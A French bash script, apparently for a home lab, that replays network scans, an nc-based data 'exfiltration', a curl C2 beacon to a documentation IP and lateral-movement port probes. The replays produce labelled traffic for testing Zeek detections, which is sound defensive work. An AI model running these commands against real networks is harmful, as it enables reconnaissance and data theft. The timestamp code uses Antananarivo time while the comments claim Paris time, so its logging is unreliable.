#!/bin/bash
# Rejoue les scénarios d'attaque N fois et journalise chaque essai.
# À lancer sur l'HÔTE PROXMOX (de préférence avec nohup / tmux : la campagne dure des heures).
#
# Usage : bash run_scenarios.sh [N=10] [ECART_MIN=15]
#
# Chaque attaque démarre 1 minute après une limite de fenêtre de 5 minutes, de sorte que
# toute l'attaque (< 1 minute) tombe dans UNE seule fenêtre de features. Les heures sont
# journalisées en heure de Paris, comme celles de la VM Zeek.
#
# Résultat : /root/attack_log.csv, au même format que attack_scenarios.csv
# (device,src_ip,attack_start,attack_end,scenario_name).
#
# Prérequis (vérifiés au démarrage) :
#   - CT107 : nmap installé            - CT108 : nc, et /tmp/fake_exfil.bin (5 Mo)
#   - CT109 : curl installé            - VM dev : listener TCP sur le port 2121
# Aucun autre trafic ne doit être généré par ces conteneurs pendant la campagne
# (pas d'apt, pas de ping manuel) : il fausserait l'attribution des détections.

N=${1:-10}
GAP_MIN=${2:-15}
LOG=/root/attack_log.csv
NO_WAIT=${NO_WAIT:-0}     # NO_WAIT=1 : pour tester le script sans attendre (ne pas utiliser en vrai)

ts() { TZ=Indian/Antananarivo date '+%Y-%m-%d %H:%M:%S'; }

wait_slot() {
  [ "$NO_WAIT" = "1" ] && return
  local now next
  now=$(date +%s)
  next=$(( (now / 300 + 1) * 300 + 60 ))
  sleep $(( next - now ))
}

run() {                       # run <équipement> <ip> <nom> <commande...>
  local dev=$1 ip=$2 name=$3
  shift 3
  wait_slot
  local t0 t1
  t0=$(ts)
  "$@" > /dev/null 2>&1
  t1=$(ts)
  echo "$dev,$ip,$t0,$t1,$name" >> "$LOG"
  echo "[$t0 -> $t1] $name"
}

pause() { [ "$NO_WAIT" = "1" ] || sleep $(( GAP_MIN * 60 )); }

# --- Vérifications préalables ---
command -v pct > /dev/null 2>&1 || { echo "ERREUR : commande 'pct' introuvable : ce script se lance sur l'HÔTE PROXMOX, pas sur la VM Zeek"; exit 1; }
pct exec 107 -- which nmap > /dev/null 2>&1 || { echo "ERREUR : nmap absent du CT107"; exit 1; }
pct exec 109 -- which curl > /dev/null 2>&1 || { echo "ERREUR : curl absent du CT109"; exit 1; }
pct exec 108 -- test -s /tmp/fake_exfil.bin || pct exec 108 -- sh -c 'head -c 5000000 /dev/urandom > /tmp/fake_exfil.bin'
pct exec 108 -- nc -zv -w2 192.168.1.10 2121 > /dev/null 2>&1 \
  || { echo "ERREUR : rien n'écoute sur 192.168.1.10:2121 (listener de l'exfiltration)"; exit 1; }

[ -f "$LOG" ] || echo "device,src_ip,attack_start,attack_end,scenario_name" > "$LOG"
echo "Campagne : $N essais x 4 scénarios, un toutes les $GAP_MIN min -> $LOG"

for i in $(seq 1 "$N"); do
  echo "=== Essai $i / $N ==="

  run camera 192.168.1.16 scan_reseau \
    pct exec 107 -- nmap -sT -p 1-1000 192.168.1.0/24 -T4
  pause

  run printer 192.168.1.17 exfiltration_5Mo \
    pct exec 108 -- sh -c 'nc -w 10 192.168.1.10 2121 < /tmp/fake_exfil.bin'
  pause

  # IP de destination différente à chaque essai : n_novel_dst ne vaut 1 qu'à la 1re apparition
  C2_IP="198.51.100.$(( 20 + i ))"
  run biometric 192.168.1.18 c2_beacon \
    pct exec 109 -- sh -c "for k in 1 2 3 4 5; do curl -s --connect-timeout 2 http://$C2_IP:8080/beacon; sleep 3; done"
  pause

  run printer 192.168.1.17 mouvement_lateral \
    pct exec 108 -- sh -c 'for t in 192.168.1.11 192.168.1.14 192.168.1.15; do for p in 22 3389 445; do nc -zv -w1 $t $p; done; done'
  pause
done
echo "Campagne terminée : $(( $(wc -l < "$LOG") - 1 )) attaques journalisées."
